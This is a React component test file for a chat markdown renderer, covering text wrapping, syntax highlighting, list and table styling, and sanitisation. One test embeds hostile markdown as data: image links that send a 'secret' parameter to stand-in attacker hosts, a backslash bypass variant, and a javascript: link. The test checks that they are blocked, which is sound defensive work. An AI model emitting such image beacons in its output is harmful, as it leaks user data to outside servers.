// src/app/features/chat/components/BubbleMarkdown.test.tsx
import React from "react";
import { render, screen, waitFor } from "@testing-library/react";
import { describe, it, expect, vi, beforeEach } from "vitest";
import { BubbleMarkdown } from "./BubbleMarkdown";
import { _resetRehypeHighlightCacheForTests } from "./codeHighlighter";

vi.mock("next/dynamic", () => ({
  default: () => {
    return function DynamicMock() {
      return null;
    };
  },
}));

vi.mock("../hooks/useLanguage", () => ({
  useLanguage: () => ({
    language: "en",
    setLanguage: vi.fn(),
    t: (key: string) => key,
    langs: ["vi", "en"] as const,
  }),
}));

describe("BubbleMarkdown", () => {
  describe("User plain-text rendering (isBot={false})", () => {
    it("TC-UB-02/NP-1: uses whitespace-pre-wrap and wrap-anywhere without break-words or break-all", () => {
      const prose =
        "Đây là một đoạn văn bản thông thường nhiều từ tiếng Việt và English prose để kiểm tra xuống dòng tự nhiên theo ranh giới khoảng trắng.";

      render(<BubbleMarkdown isBot={false} content={prose} className="custom-user-cls" />);

      const span = screen.getByText(prose);
      expect(span.tagName).toBe("SPAN");
      expect(span).toHaveClass("whitespace-pre-wrap", "wrap-anywhere", "custom-user-cls");
      expect(span).not.toHaveClass("break-words");
      expect(span).not.toHaveClass("break-all");
    });

    it("TC-UB-03/TC-UB-04: preserves newlines and wraps mixed prose + long unbroken Google Docs URL", () => {
      const mixedContent =
        "Xem giúp mình link này:\nhttps://docs.google.com/document/d/1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789/edit?usp=sharing&tab=t.0&very_long_param=" +
        "x".repeat(140);

      const { container } = render(<BubbleMarkdown isBot={false} content={mixedContent} />);

      const span = container.querySelector("span");
      expect(span).toBeInTheDocument();
      expect(span?.textContent).toBe(mixedContent);
      expect(span).toHaveClass("whitespace-pre-wrap", "wrap-anywhere");
      expect(span).not.toHaveClass("break-words");
    });
  });

  describe("Assistant markdown rendering (isBot={true})", () => {
    beforeEach(() => {
      _resetRehypeHighlightCacheForTests();
    });

    it("D4-F04: lazily loads rehype-highlight only for completed fenced code blocks and applies .hljs classes", async () => {
      const { rerender, container } = render(
        <BubbleMarkdown isBot={true} isStreaming={true} content={"```ts\nconst x = 1;\n```"} />
      );
      expect(container.querySelector(".hljs-keyword")).toBeNull();

      rerender(
        <BubbleMarkdown isBot={true} isStreaming={false} content={"```ts\nconst x = 1;\n```"} />
      );
      await waitFor(() => {
        expect(container.querySelector(".hljs-keyword")).not.toBeNull();
      });
    });

    it("TC-UB-09: preserves .chat-markdown container classes and break-all on markdown links", () => {
      const url =
        "https://www.amazon.com/dp/B09V3KXJPB?dib=eyJ2IjoiMSJ9.very_long_token_without_spaces";
      const { container } = render(
        <BubbleMarkdown isBot={true} content={`Check [this link](${url}) and normal text.`} />
      );

      const wrapper = container.querySelector(".chat-markdown");
      expect(wrapper).toBeInTheDocument();
      expect(wrapper).toHaveClass("chat-markdown-container", "w-full", "overflow-hidden");

      const link = screen.getByRole("link", { name: "this link" });
      expect(link).toHaveAttribute("href", url);
      expect(link).toHaveClass("break-all");
    });

    it("TC-06: uses single pl-5 list indent without ml-6, trims edge margins on wrapper, and keeps table cell constraints", () => {
      const { container } = render(
        <BubbleMarkdown
          isBot={true}
          content={`## Heading\n\n- Bullet item\n\n1. Ordered item\n\n| Col A | Col B |\n| --- | --- |\n| Val 1 | Val 2 |`}
        />
      );

      const wrapper = container.querySelector(".chat-markdown");
      expect(wrapper).toHaveClass("[&>*:first-child]:mt-0", "[&>*:last-child]:mb-0");

      const ul = container.querySelector("ul");
      const ol = container.querySelector("ol");
      expect(ul).toHaveClass("pl-5", "space-y-1.5");
      expect(ul).not.toHaveClass("ml-6");
      expect(ol).toHaveClass("pl-5", "space-y-1.5");
      expect(ol).not.toHaveClass("ml-6");

      const th = container.querySelector("th");
      const td = container.querySelector("td");
      expect(th).toHaveClass("whitespace-nowrap");
      expect(td).toHaveClass("min-w-[80px]");
    });

    it("D2-F03 / D2-F09 / NP-09: blocks external Markdown images and neutralizes javascript: links", () => {
      const md = [
        "![leak](https://attacker.example/px?d=secret)",
        "![bs](/\\attacker.com/px?d=secret)",
        "![svg](data:image/svg+xml;base64,PHN2Zz4=)",
        "[click](javascript:alert(1))",
      ].join("\n\n");

      const { container } = render(<BubbleMarkdown isBot={true} content={md} />);
      expect(container.querySelector("img")).toBeNull();
      const openLink = screen.getByRole("link", { name: /markdownOpenExternalImage/ });
      expect(openLink).toHaveAttribute("href", "https://attacker.example/px?d=secret");
      expect(openLink).toHaveAttribute("rel", "noopener noreferrer");

      expect(container.textContent).toContain("markdownExternalImageBlocked");
      const evilLink = screen.queryByRole("link", { name: "click" });
      if (evilLink) {
        expect(evilLink).toHaveAttribute("href", "#");
      }
    });
  });
});
